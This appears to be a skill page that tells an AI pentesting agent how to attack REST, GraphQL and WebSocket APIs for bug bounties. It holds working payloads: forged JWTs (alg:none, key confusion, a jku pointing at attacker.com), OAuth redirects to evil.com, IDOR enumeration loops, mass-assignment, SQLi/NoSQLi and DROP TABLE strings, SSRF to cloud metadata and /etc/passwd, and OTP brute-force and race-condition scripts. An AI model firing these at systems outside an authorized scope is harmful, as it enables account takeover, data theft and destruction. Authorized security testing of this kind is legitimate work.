---
name: api_security
description: Deep offensive security analysis of REST, GraphQL, and WebSocket APIs for bug bounty hunting and penetration testing.
---

> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

> Tools: this page names burp, turbo intruder, gau, waybackurls, which EVA's sandbox doesn't have; `eva/tool_map` says what to use instead.
> Original text of this page, unchanged: `/workspace/eva-skills/original/api_security.md`.

# API Security — Offensive Analysis

Think like an attacker who has full API documentation and can send arbitrary
requests. Your job is to find auth bypasses, authorization flaws, injection
points, and business logic vulnerabilities across REST, GraphQL, and WebSocket APIs.

Always produce output in three structured sections:

```
## 🔍 Findings
## 🎯 Payloads & PoCs
## 🕵️ Recon
```

Never skip a section. If nothing applies, briefly state why.

---

## Phase 1 — Reconnaissance

### 1.1 Endpoint Discovery

```bash
# Swagger/OpenAPI discovery
curl https://target.com/swagger.json
curl https://target.com/openapi.json
curl https://target.com/api-docs
curl https://target.com/v1/swagger.json
curl https://target.com/api/swagger-ui.html
# Wordlist: https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/api/openapi.txt

# Version enumeration
ffuf -u https://target.com/FUZZ/users -w versions.txt
# Wordlist: v1 v2 v3 v4 api/v1 api/v2 rest/v1

# Endpoint fuzzing from JS
# Extract from JS files first
waybackurls target.com | grep api | sort -u
gau target.com | grep api
katana -u https://target.com -jc | grep -oE '"[^"]*api[^"]*"'
```

### 1.2 Swagger/OpenAPI Parsing

When you have an OpenAPI spec, extract:
1. All endpoints + HTTP methods
2. Required auth headers per endpoint
3. Parameters per endpoint (query, path, body, header)
4. Request body schemas — flag arrays, nested objects, `id` fields
5. Response schemas — flag sensitive fields returned
6. Security definitions — apiKey location, OAuth scopes

Build a priority list:
- Admin endpoints (`/admin`, `/internal`, `/management`)
- User-scoped resources with ID params (`/users/{id}`, `/orders/{orderId}`)
- Bulk/batch endpoints
- Export/download endpoints
- Webhook endpoints
- Password reset / auth flows
- File upload endpoints

---

## Phase 2 — Authentication Analysis

### 2.1 JWT — Full Attack Surface

**Decode without library:**
```bash
echo "eyJ..." | cut -d. -f1 | base64 -d 2>/dev/null | python3 -m json.tool
echo "eyJ..." | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool
```

**Attack 1 — Algorithm confusion (alg:none):**
```python
import base64, json

header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({"sub":"admin","role":"admin","exp":9999999999}).encode()).rstrip(b'=')
token = header.decode() + '.' + payload.decode() + '.'
print(token)
```

**Attack 2 — RS256 → HS256 key confusion:**
```python
# Use public key as HMAC secret
import hmac, hashlib, base64, json

pub_key = open('public.pem','rb').read()
header = base64.urlsafe_b64encode(json.dumps({"alg":"HS256","typ":"JWT"}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({"sub":"admin"}).encode()).rstrip(b'=')
msg = header + b'.' + payload
sig = base64.urlsafe_b64encode(hmac.new(pub_key, msg, hashlib.sha256).digest()).rstrip(b'=')
print((msg + b'.' + sig).decode())
```

**Attack 3 — Secret brute force:**
```bash
hashcat -a 0 -m 16500 <jwt> /usr/share/wordlists/rockyou.txt
python3 jwt_tool.py <jwt> -C -d /usr/share/wordlists/rockyou.txt
```

**Attack 4 — kid header injection:**
```json
{"alg":"HS256","kid":"../../dev/null","typ":"JWT"}
```
Sign with empty string as secret — if `kid` is used in SQL: `' UNION SELECT 'attackerkey'--`

**Attack 5 — jku/x5u header injection:**
```json
{"alg":"RS256","jku":"https://attacker.com/jwks.json","typ":"JWT"}
```
Host your own JWKS with your key pair.

**Claims to manipulate:**
`role`, `admin`, `isAdmin`, `scope`, `permissions`, `groups`, `plan`, `tier`, `exp`, `sub`, `user_id`, `org_id`

---

### 2.2 OAuth 2.0 Attacks

**State parameter — CSRF:**
```
Remove state param entirely. If auth completes → CSRF on OAuth flow.
```

**Redirect URI manipulation:**
```
Original: redirect_uri=https://app.com/callback
Test:
  redirect_uri=https://app.com.evil.com/callback
  redirect_uri=https://app.com/callback/../../../evil
  redirect_uri=https://app.com/callback?extra=https://evil.com
  redirect_uri=https://evil.com%2Fapp.com/callback   (URL encoding)
```

**Token leakage via Referer:**
```
If implicit flow used (response_type=token) and app loads third-party resources,
access_token appears in Referer header to external servers.
```

**Authorization code replay:**
```
Capture code, use it twice. If second use works → no single-use enforcement.
```

**Scope escalation:**
```
Request: scope=read
Modify to: scope=read write admin
```

---

### 2.3 API Key & Token Tests

```bash
# Remove auth entirely
curl https://api.target.com/v1/users/123 -H "Authorization: "
curl https://api.target.com/v1/users/123  # no auth header at all

# Use expired token
curl https://api.target.com/v1/users/123 -H "Authorization: Bearer <expired_jwt>"

# Swap tokens between accounts (account A token → account B endpoint)
curl https://api.target.com/v1/users/456 -H "Authorization: Bearer <account_A_token>"

# HTTP method override
curl -X POST https://api.target.com/v1/admin/users \
  -H "X-HTTP-Method-Override: GET" -H "Authorization: Bearer <normal_token>"
```

---

## Phase 3 — Authorization Flaws (OWASP API1-API5)

### 3.1 BOLA — Broken Object Level Authorization

The highest-yield attack in API testing. Test every endpoint with an ID param.

```bash
# Enumerate users
for id in {1..100}; do
  curl -s "https://api.target.com/v1/users/$id" -H "Authorization: Bearer <token>" \
    -w "\n%{http_code} $id\n" | grep -v "^{}" | tail -1
done

# UUIDs — predict or enumerate from other responses
# Look for UUIDs in: pagination responses, activity logs, notification payloads

# IDOR via indirect reference
GET /api/orders?user=me           → GET /api/orders?user=admin
GET /api/invoices/mine            → GET /api/invoices/all
GET /api/profile                  → GET /api/profile?id=2
POST /api/messages {"to":"user2"} → {"to":"admin"}

# IDOR in non-obvious params
GET /api/report?report_id=abc     → swap report_id
GET /api/download?file=abc123.pdf → swap filename
POST /api/share {"document_id":"x"} → swap id
```

### 3.2 BFLA — Broken Function Level Authorization

```bash
# Admin endpoints with normal user token
GET  /api/v1/admin/users
GET  /api/v1/admin/settings
POST /api/v1/admin/users          # create user
DELETE /api/v1/users/{id}        # delete another user
PUT  /api/v1/users/{id}/role     # privilege escalation

# HTTP verb abuse
# Endpoint only validates POST/GET, not PUT/DELETE
PUT    /api/v1/users/1 {"role":"admin"}
PATCH  /api/v1/users/1 {"is_admin":true}
DELETE /api/v1/users/2

# Version abuse — older version may lack auth
GET /api/v1/admin/users  → 403
GET /api/v2/admin/users  → 403
GET /api/v3/admin/users  → 200  (v3 forgot auth check)
GET /api/admin/users     → 200  (no version = no auth)
```

### 3.3 Mass Assignment

```bash
# Find request body, add privileged fields
# Original
POST /api/users/register
{"username":"test","password":"pass","email":"test@test.com"}

# Attack — add role/admin fields
POST /api/users/register
{"username":"test","password":"pass","email":"test@test.com","role":"admin","is_admin":true,"plan":"enterprise","credits":99999}

# Update endpoint
PUT /api/users/me
{"name":"test"}
# Attack
{"name":"test","role":"admin","email":"admin@company.com","verified":true}

# Nested mass assignment
{"user":{"name":"test","role":"admin"}}
{"profile":{"bio":"x","admin":true}}
```

### 3.4 Excessive Data Exposure

```bash
# Look for fields the UI doesn't show but API returns
GET /api/users/me       # does it return password_hash, api_key, internal_id?
GET /api/users/{id}     # does it return other users' private data?
GET /api/search?q=test  # does search return more than displayed?

# Response filtering test
# Remove filter params
GET /api/orders?filter=mine     → GET /api/orders
GET /api/logs?user_id=123       → GET /api/logs
```

---

## Phase 4 — Injection & Business Logic

### 4.1 GraphQL — Full Attack Surface

```bash
# Introspection — enumerate everything
curl -X POST https://api.target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name fields{name type{name}}}}}"}'

# Introspection disabled? Try alternate
{"query":"{__type(name:\"User\"){fields{name}}}"}

# Field suggestion — typo reveals real field names
{"query":"{user{passwrd}}"}  # Error will suggest: "password", "password_hash"

# Batching attack — rate limit bypass
[
  {"query":"mutation{login(username:\"admin\",password:\"pass1\")}"},
  {"query":"mutation{login(username:\"admin\",password:\"pass2\")}"},
  ...×1000
]

# IDOR via nested queries
{"query":"{user(id:1){orders{items{price}} paymentMethods{cardNumber}}}"}

# Mutation — mass assignment
{"query":"mutation{updateUser(id:1,input:{role:\"admin\",is_admin:true}){id role}}"}

# GraphQL injection
{"query":"{user(username:\"admin\\\"){id email}\"}"}
```

### 4.2 Parameter Pollution & Injection

```bash
# HTTP parameter pollution
GET /api/users?id=1&id=2            # which id wins?
GET /api/transfer?amount=100&amount=0

# JSON pollution
{"id":1,"id":2}

# SSRF via URL params
POST /api/webhook {"url":"http://169.254.169.254/latest/meta-data/"}
POST /api/fetch {"url":"file:///etc/passwd"}
POST /api/import {"source":"http://internal-service:8080/admin"}
GET /api/proxy?url=http://localhost/admin

# SQLi signals
GET /api/users?sort=id'--
GET /api/search?q=1' OR '1'='1
POST /api/filter {"order":"id; DROP TABLE users--"}

# NoSQLi
POST /api/login {"username":"admin","password":{"$gt":""}}
POST /api/login {"username":{"$regex":"^admin"},"password":{"$gt":""}}
GET /api/users?filter[password][$gt]=

# SSTI
POST /api/template {"name":"{{7*7}}"}
POST /api/render {"template":"${7*7}"}
```

### 4.3 Rate Limiting & Business Logic

```bash
# Rate limit bypass techniques
# Header spoofing
X-Forwarded-For: 1.2.3.4          # rotate IPs
X-Real-IP: 1.2.3.4
X-Originating-IP: 1.2.3.4
CF-Connecting-IP: 1.2.3.4

# Endpoint variation
POST /api/v1/login
POST /api/V1/login
POST /api/v1/Login
POST /api/v1/login/

# OTP/code brute force
for code in {000000..999999}; do
  curl -s -X POST https://api.target.com/v1/verify \
    -d "{\"code\":\"$code\"}" -H "Content-Type: application/json" | grep -v "invalid"
done

# Race condition — concurrent requests
# Use Burp Turbo Intruder or:
for i in {1..20}; do
  curl -s -X POST https://api.target.com/v1/redeem \
    -H "Authorization: Bearer <token>" \
    -d '{"coupon":"SAVE50"}' &
done; wait

# Negative value / integer overflow
POST /api/transfer {"amount":-100}   # credit instead of debit?
POST /api/buy {"quantity":-1}        # get refund?
POST /api/buy {"quantity":999999999} # overflow to small number?
```

---

## Findings Section Format

```
### [SEVERITY] Finding Name
**Type**: OWASP API Top 10 class / CWE-XXX
**Endpoint**: METHOD /api/path
**Parameter**: field name or header
**Evidence**: request + response snippet showing the issue
**Impact**: what attacker achieves
**Reproducibility**: exact curl command
**Confidence**: High / Medium / Low
```

Severity: **Critical** / **High** / **Medium** / **Low** / **Informational**

---

## Payloads & PoCs Section Format

```
### PoC for [Finding Name]

**Request:**
[exact curl or HTTP request]

**Response:**
[key part of response proving the issue]

**Impact**: [what attacker gets]
**Bypass variants:**
[if WAF/filter present, list bypass approaches]
```

---

## Recon Section Format

- **Endpoints to prioritize** — based on what was found
- **Parameters to fuzz** — specific fields and injection types
- **Correlations** — how findings chain (e.g., IDOR + mass assignment = full account takeover)
- **Tools** — Burp extensions (AuthMatrix, Autorize, Param Miner), Nuclei API templates

---

## Vuln Class Quick Reference

| Class | OWASP API | Key Signal | CWE |
|-------|-----------|-----------|-----|
| BOLA/IDOR | API1 | ID param, object access | CWE-284 |
| Broken Auth | API2 | No token = 200, expired works | CWE-287 |
| Mass Assignment | API3 | Extra fields accepted | CWE-915 |
| Excessive Exposure | API3 | API returns more than UI shows | CWE-213 |
| BFLA | API5 | Normal user hits admin endpoint | CWE-285 |
| Rate Limit | API4 | No 429, no lockout | CWE-770 |
| SSRF | API7 | URL param, fetch endpoint | CWE-918 |
| JWT alg:none | API2 | Unsigned token accepted | CWE-347 |
| GraphQL introspect | API8 | Full schema exposed | CWE-200 |
| Race condition | API4 | Concurrent requests, side effects | CWE-362 |
| Parameter pollution | API8 | Duplicate params, unexpected behavior | CWE-235 |
| SQLi/NoSQLi | API8 | Error messages, logic change on ' | CWE-89 |

---

## Tone & Style

- Output curl commands that work copy-paste.
- Always show both the malicious request AND the key diff in response.
- State exact endpoint, method, and parameter for every finding.
- Never hallucinate endpoints or params not present in the input.
- Scope: authorized engagements and bug bounty in-scope assets only.
